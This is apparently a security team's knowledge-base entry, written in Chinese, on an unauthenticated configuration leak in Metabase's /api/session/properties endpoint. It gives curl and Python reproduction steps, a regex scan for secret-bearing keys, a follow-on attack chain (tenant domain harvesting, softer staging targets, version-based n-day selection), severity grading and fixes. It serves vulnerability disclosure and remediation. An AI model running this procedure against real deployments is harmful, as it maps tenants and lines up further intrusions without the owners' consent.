# Metabase /api/session/properties 未授权配置泄露

## 1. 原理

Metabase 启动时会把「公共设置」（public settings）聚合在 `GET /api/session/properties`，
供登录页/嵌入页在**未认证**状态下读取（例如判断是否已完成初始化、显示站点名）。
该端点不校验会话，因此任何能访问 443 的人都能拿到实例级配置 JSON。

在标准单实例部署里它主要是版本指纹；在白标多租户 SaaS 部署里，因为它把
`embedding-app-origins-sdk`（Signed Embedding / SDK 允许来源白名单）一起吐出来，
等价于把**全部租户后台域名台账**匿名公开。

## 2. 前置条件

- 目标为 Metabase（自托管或云），HTTPS 可达
- 无需账号 / Cookie / Authorization / 自定义头 / CSRF token
- 客户端：curl 7.x 或 python3 requests
- 本机有系统代理 / fake-ip 时必须 `--noproxy '*'`（requests 用 `trust_env=False`），
  否则代理错误页会造成假 200 / 假 JSON
- 只读 GET，建议间隔 ≥2s，不要对同一实例高频重复

## 3. 复现步骤

### 3.1 单发定性

```bash
H="https://<METABASE_HOST>"
curl -sS -k --noproxy '*' -D r1.hdr -o r1.body "$H/api/session/properties"
head -1 r1.hdr
grep -iE '^(x-metabase-version|content-type|content-length)' r1.hdr
wc -c r1.body
```

期望回显形态（实测样本，脱敏）：

```
HTTP/2 200
content-type: application/json;charset=utf-8
x-metabase-version: v1.61.11
size=132878
```

body 为 JSON 对象，关键键：

```json
{
  "version": {"date": "2026-08-05", "tag": "v1.61.11", "hash": "82ed178"},
  "instance-creation": "2023-06-10T04:06:34.12Z",
  "has-user-setup": true,
  "setup-token": null,
  "embedding-app-origins-sdk": "https://admin.<bizA>.<clientA>.<vendor> https://admin.<bizB>.<clientB>.staging.<vendor> ...",
  "site-name": "...",
  "token-features": { "...": true, "...": true },
  "engines": { "postgres": {...}, "mysql": {...}, "...": {...} }
}
```

### 3.2 稳定性复核

```bash
sleep 3
curl -sS -k --noproxy '*' -o r2.body "$H/api/session/properties"
sha256sum r1.body r2.body
wc -c r1.body r2.body
```

两次应逐字节相同。**唯一会变的是 `version.date`**（Metabase 每日检查新版本会刷新该日期），
所以严格比对时先把 `version.date` 归一化，或用同一天内的两次请求。

### 3.3 解析租户台账与版本

```bash
python3 - <<'PY'
import json
d = json.load(open('r1.body'))
print('version:', d.get('version'))
print('instance-creation:', d.get('instance-creation'))
print('has-user-setup:', d.get('has-user-setup'), '| setup-token:', d.get('setup-token'))
tf = d.get('token-features') or {}
print('token-features count:', len(tf) if isinstance(tf, dict) else type(tf))
for k in ('site-name', 'admin-email', 'site-locale', 'application-name'):
    if k in d:
        print(f'{k} => {d[k]}')
origins = str(d.get('embedding-app-origins-sdk') or '').split()
print('origins total:', len(origins))
for u in origins:
    print('  ', u)
PY
```

判据：`origins total > 0` 且每项是完整域名 → `embedding-app-origins-sdk`
白名单即租户/客户台账。按主机名可区分 prod（`admin.<biz>.<client>.<vendor>`）与
staging（`admin.<biz>.<client>.staging.<vendor>`），staging 主机通常是后续较软的目标。

### 3.4 敏感值扫描（定级必做）

```bash
python3 - <<'PY'
import json, re
d = json.load(open('r1.body'))
bad = re.compile(r'secret|password|passwd|token|smtp|api[-_]?key|credential|jwt|ldap|saml|oidc|private', re.I)
hits = 0
for k, v in d.items():
    if bad.search(k) and v not in (None, '', [], {}, False):
        hits += 1
        print('SENSITIVE?', k, '=', str(v)[:120])
print('sensitive non-empty keys:', hits)
body = json.dumps(d)
print('engines share: %.1f%%' % (100.0 * len(json.dumps(d.get('engines') or {})) / len(body)))
PY
```

实测样本结论：`engines`（19 个数据库驱动 schema）占 **91.5%** 体积；
`secret/password/token/smtp/api-key/credential/jwt/ldap/saml/oidc` 类键**无非空值**
（`email-configured? = false`、`google-auth-client-id = null`、`oidc-login-providers = []`、
`session-cookies = null`）。所以这是**配置面/拓扑面泄露，不是凭据泄露** → 定级 low。

若扫描出现非空 SMTP 口令、`mb-*` 密钥、云存储凭据，则升级为 medium/high 单独复核。

## 4. 判据汇总（三条同时成立才算命中）

1. HTTP 200 + `content-type: application/json`，**不是** 401/403/302 登录跳转；
2. 响应头带 `x-metabase-version`，正文含 `version.{date,tag,hash}`；
3. 正文含 `token-features` / `has-user-setup` / `engines` 等 Metabase 特有键。
   加分：`embedding-app-origins-sdk` 非空（多租户台账）、`instance-creation` 有值（实例年龄）。

## 5. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但 body 是 HTML / 几百字节 | 打到反代默认页、SPA 或 WAF 挑战页 | 核对 `x-metabase-version` 响应头；换 Host / 换源站 IP |
| 200 JSON 但结构不是 Metabase | 本机代理返回的假响应 | `--noproxy '*'` / `requests(trust_env=False)`，比对 content-length |
| 401 / 403 / `{"errors":{...}}` | 加固版把 properties 收窄为登录可见 | 退到 `/api/health`、`/api/public/settings`、公开 dashboard 面，或记录该实例已加固 |
| 302 → `/auth/login` | 前面套了统一登录网关（如 SSO 反代），请求未到 Metabase | 从网关白名单路径或嵌入页 `/public/*` 入手 |
| 只有 `engines` 没有 `embedding-app-origins-sdk` | 非白标部署 / 该设置未配置 / 老版本键名不同 | 查 `embedding-app-origins-*` 全族、`site-name`，本实例只算版本指纹（更低价值） |
| 拿不到 Metabase 主机名 | 实例不在主域 | 从同组织前端配置 grep `METABASE_INSTANCE_URL`（见 kb 608），或扫 `data./bi./analytics./metabase.` 子域 |

## 6. 同类目标上的利用链

1. **找实例**：白标/Next.js 站点的 `NEXT_PUBLIC_METABASE_INSTANCE_URL`
   （kb `lenk-nextjs-auth-error-inline-env-unauth-tenant-map-leak`，id=608）常直接给出该主机；
2. **取台账**：本端点拿到 `embedding-app-origins-sdk` 全部 `admin.*` 租户域名；
3. **横向扩面**：对每个租户域名复跑登录面 / OIDC / 前端 bundle 审计；
4. **选 nday**：`version.tag` + `hash` 精确定位版本，对 Metabase 历史 pre-auth 漏洞表；
   注意**未授权读配置 ≠ 可利用 RCE/SQLi**，必须再单独验证；
5. **同源未授权面**：`/api/health`、`/api/public/*`、公开 question/dashboard 的 UUID 哈希，
   常与 properties 同批暴露，一并枚举。

## 7. 价值判断与定级口径

- 真正泄露项：租户/客户域名台账、精确版本、实例创建时间、EE 能力矩阵、登录/密码策略开关；
- 非泄露项：`engines` 驱动 schema（占 90%+ 体量）、公开站点名、has-user-setup 布尔值；
- 未包含：口令、API key、JWT、SMTP 凭据、内网 IP（本样本已逐一扫描确认）；
- 因此单独定 **low**；若同一实例同时给出可用凭据或 `setup-token` 非空
  （未初始化实例，任何人可接管管理员），必须立刻升为 critical 并单独建条。

## 8. 修复建议

- 在反代/WAF 层对 `/api/session/properties` 做返回字段裁剪，或只对已认证会话返回完整对象；
- 不要把 `embedding-app-origins-sdk`（租户域名白名单）放进 public settings；
- 版本号不要通过 `x-metabase-version` 头与 `version` 字段同时外泄；
- 及时升级 Metabase（按 tag 对表消除已知 nday）。